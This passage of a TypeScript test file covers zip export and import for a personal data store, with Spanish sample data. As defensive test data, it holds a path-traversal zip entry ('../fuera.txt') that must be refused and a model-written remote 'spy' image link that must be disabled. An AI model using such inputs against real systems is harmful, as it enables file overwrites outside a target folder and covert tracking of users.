        "..",
        "Sin título",
      ]),
    );
    expect(paths).toEqual(
      expect.arrayContaining(["json/_con.ndjson", "csv/_con.csv", "_con/Uno.md"]),
    );
    for (const p of paths)
      for (const part of p.split("/")) {
        expect(part).not.toMatch(/^(con|prn|aux|nul|com\d|lpt\d)(\.|$)/i);
        expect(Buffer.byteLength(part)).toBeLessThan(255);
      }
    // And it comes back whole.
    const back = store();
    const r = importExport(readZip(writeZip(exportFiles(s))), back, { apply: true });
    expect([r.created, r.failed]).toEqual([titles.length + 1, []]);
  });

  it("streams: an attachment is read only when its turn comes, a part at a time, and the chunks are the same zip", () => {
    const a = store();
    zoneFiles(a, { "uno.pdf": "%PDF-1.7 uno inventado", "dos.pdf": "%PDF-1.7 dos inventado" });
    let reads = 0;
    const counted = new Proxy(a, {
      get: (t, k) =>
        k === "fileChunks"
          ? (sha: string) => {
              reads++;
              return t.fileChunks(sha);
            }
          : Reflect.get(t, k),
    });
    const chunks = exportChunks(counted, { now: NOW });
    expect(reads).toBe(0); // nothing read yet: the list says each file's type without its bytes
    const all: Buffer[] = [];
    for (const c of chunks) all.push(c);
    expect(reads).toBe(2);
    expect(Buffer.concat(all).equals(exportZip(a, { now: NOW }))).toBe(true);
    expect(text(readZip(Buffer.concat(all)), "README.md")).toContain("Boni");
    expect(Buffer.concat([...zipChunks([], NOW)]).equals(writeZip([], NOW))).toBe(true);
  });

  it("by default the file's labels are only claims: at most imported, from the export", () => {
    const files = new Map(exportFiles(filled(), { now: NOW }).map((e) => [e.path, entryData(e)]));
    const b = store();
    importExport(files, b, { apply: true, name: "copia.zip" });
    const ana = b
      .list("t_persona")
      .find((x) => x.entity.values.f_vault_path === "registros/personas/ana-ejemplo.md");
    expect(ana?.labels.f_tags?.integrity).toBe("imported");
    expect(ana?.labels.$body?.integrity).toBe("external");
    expect(ana?.labels.f_tags?.sources).toContainEqual({ kind: "export", id: "copia.zip" });
    // A label edited in the file to say "user" is still only imported.
    const edited = new Map(files);
    const line = text(files, "json/persona.ndjson").replaceAll(
      '"integrity":"imported"',
      '"integrity":"user"',
    );
    edited.set("json/persona.ndjson", Buffer.from(line));
    const c = store();
    importExport(edited, c, { apply: true });
    for (const s of c.list("t_persona"))
      for (const l of Object.values(s.labels)) expect(l.integrity).not.toBe("user");
  });

  it("refuses what is not an export, and a zip that would write outside or is damaged", () => {
    expect(() => importExport(new Map([["x.txt", Buffer.from("x")]]), store())).toThrow(
      ExportFormatError,
    );
    expect(() => readZip(writeZip([{ path: "../fuera.txt", data: Buffer.from("x") }]))).toThrow(
      ZipError,
    );
    const zip = writeZip([{ path: "a.txt", data: Buffer.from("hola hola hola") }]);
    zip[40] = (zip[40] as number) ^ 0xff; // inside the packed data
    expect(() => readZip(zip)).toThrow();
  });
});

describe("the user's pages (problem 321)", () => {
  const page = (s: UserStore, title: string, blocks: unknown[], parent = "", by = "user") =>
    s.create(
      "page",
      Object.fromEntries(
        Object.entries({
          f_title: title,
          f_icon: "",
          f_parent: parent,
          f_position: "0",
          f_spec: JSON.stringify({ version: 1, blocks }),
        }).map(([k, value]) => [
          k,
          { value, label: label(by as "user" | "model", "personal", [{ kind: "code", id: "x" }]) },
        ]),
      ) as Writes,
      { actor: "system" },
    ).entity.id;
  const notes = (s: UserStore) =>
    new Map(
      exportFiles(s, { now: NOW })
        .filter((e) => e.path.startsWith("paginas/") || e.path === "README.md")
        .map((e) => [e.path, entryData(e).toString("utf8")]),
    );

  it("each is a Markdown file, its subpages and tables as links, and the README names them", () => {
    const s = store();
    makeType(s, "tarea", "Tareas", []);
    const home = page(s, "Huerto: plan", []);
    const sub = page(s, "Semillas", [{ id: "a", type: "todo", text: "Comprar", done: true }], home);
    page(s, "Semillas", [
      { id: "h", type: "heading", level: 2, text: "Notas" },
      { id: "t", type: "text", text: "Regar los lunes." },
      { id: "p", type: "page", page: sub },
      { id: "d", type: "database", source: "t_tarea", view: { layout: "table" } },
      { id: "n", type: "number", collection: "t_tarea" },
    ]);
    const made = notes(s);
    expect([...made.keys()].sort()).toEqual([
      "README.md",
      "paginas/Huerto plan.md",
      "paginas/Semillas 2.md",
      "paginas/Semillas.md",
    ]);
    const inner = [...made].find(([, t]) => t.includes("- [x] Comprar"))?.[1] ?? "";
    expect(inner).toContain("# Semillas\n");
    expect(inner).toContain("[[Huerto plan]]");
    const other = [...made].find(([, t]) => t.includes("Regar"))?.[1] ?? "";
    expect(other).toContain("## Notas\n\nRegar los lunes.");
    expect(other).toMatch(/\[\[Semillas( 2)?\]\]/);
    expect(other).toContain("[Tareas](../csv/tarea.csv)");
    // What Markdown cannot say is kept whole, as a block of code.
    expect(other).toContain('"type":"number"');
    expect(made.get("README.md")).toContain("`paginas/*.md`: tus páginas (3)");
  });

  it("text a model wrote in one has its remote images turned off; a collection called «paginas» keeps its own folder", () => {
    const s = store();
    const type = makeType(s, "paginas", "Páginas de un libro", []);
    entry(s, type, "x.md", { title: "Cubierta" });
    page(
      s,
      "Del modelo",
      [{ id: "t", type: "text", text: "![x](https://example.com/espia.png)" }],
      "",
      "model",
    );
    const all = exportFiles(s, { now: NOW }).map((e) => e.path);
    expect(all).toContain("paginas-notas/Cubierta.md");
    expect(notes(s).get("paginas/Del modelo.md")).not.toContain("![x](https://");
  });
});

describe("task 257 · an export of a grown account comes back", () => {
  it("collections inside others, and rows that point to what was deleted, lose nothing else", () => {
    const s = store();
    const cat = makeType(s, "categoria", "Categoría", []);
    const old = makeType(s, "viejo", "Viejo", []);
    const link = (key: string, target: string, many: boolean) =>
      field(key, "relation", { relation: { target, many } });
    const mov = makeType(s, "movimiento", "Movimiento", [
      field("amount", "number"),
      link("category", cat, false),
      link("others", cat, true),
      link("old", old, false),
    ]);
    // Before its mother by name, as the export writes them.
    s.applySchema(
      {
        op: "create_type",
        type: {
          ...(s.schema().types[mov] as TypeDef),
          id: "t_abono",
          key: "abono",
          name: "Abonos",
          parent: mov,
          fields: [field("note", "text")],
        },
      },
      META,
    );
    // D-100: more closed than its mother, whose level comes first and holds in it too; a part of it, more open.
    s.setAiAccess(mov, "opaque", "user:portatil");
    s.setAiAccess("t_abono", "private", "user:portatil");
    const open = [{ field: "f_note", op: "is", value: "x" }];
    s.setAiRule({ type: "t_abono", filter: open, level: "visible" }, "user:portatil", {
      unlock: true,
    });
    const [a, b, c, moved] = ["uno", "dos", "tres", "cuatro"].map((title) =>
      entry(s, cat, title, { title }),
    );
    const others = [a, b, moved, c];
    const row = entry(s, mov, "m", { title: "m", amount: -5.5, category: a, others });
    const inside = entry(s, "t_abono", "h", { title: "h", amount: 3, category: b, note: "x" });
    s.remove(a as string, META);
    // In a collection the relation is not to since: it alone does not come back, never the rest with it (task 334).
    s.retype(moved as string, mov, META);
    s.applySchema({ op: "archive_type", type: old, archived: true }, META);

    const back = store();
    const files = new Map(exportFiles(s, { now: NOW }).map((e) => [e.path, entryData(e)]));
    const r = importExport(files, back, { apply: true, trustLabels: true });
    expect(back.schema().types.t_abono).toMatchObject({ parent: mov });
    expect(back.aiAccess()).toMatchObject({ [mov]: "opaque", t_abono: "private" });
    expect(levelsOf(back)).toEqual([["t_abono", "visible", { f_note: "text" }, open]]);
    expect(r.limits).toEqual([]);
    expect(back.get(row)?.entity.values).toMatchObject({ f_amount: -5.5, f_others: [b, c] });
    expect(back.get(row)?.entity.values.f_category ?? null).toBeNull();
    expect(back.get(inside)?.entity.values).toMatchObject({
      f_amount: 3,
      f_category: b,
      f_note: "x",
    });
    // What does not come is said.
    expect(new Set(r.failed.map((f) => f.id))).toEqual(new Set(["movimiento.old", row]));
  });
});
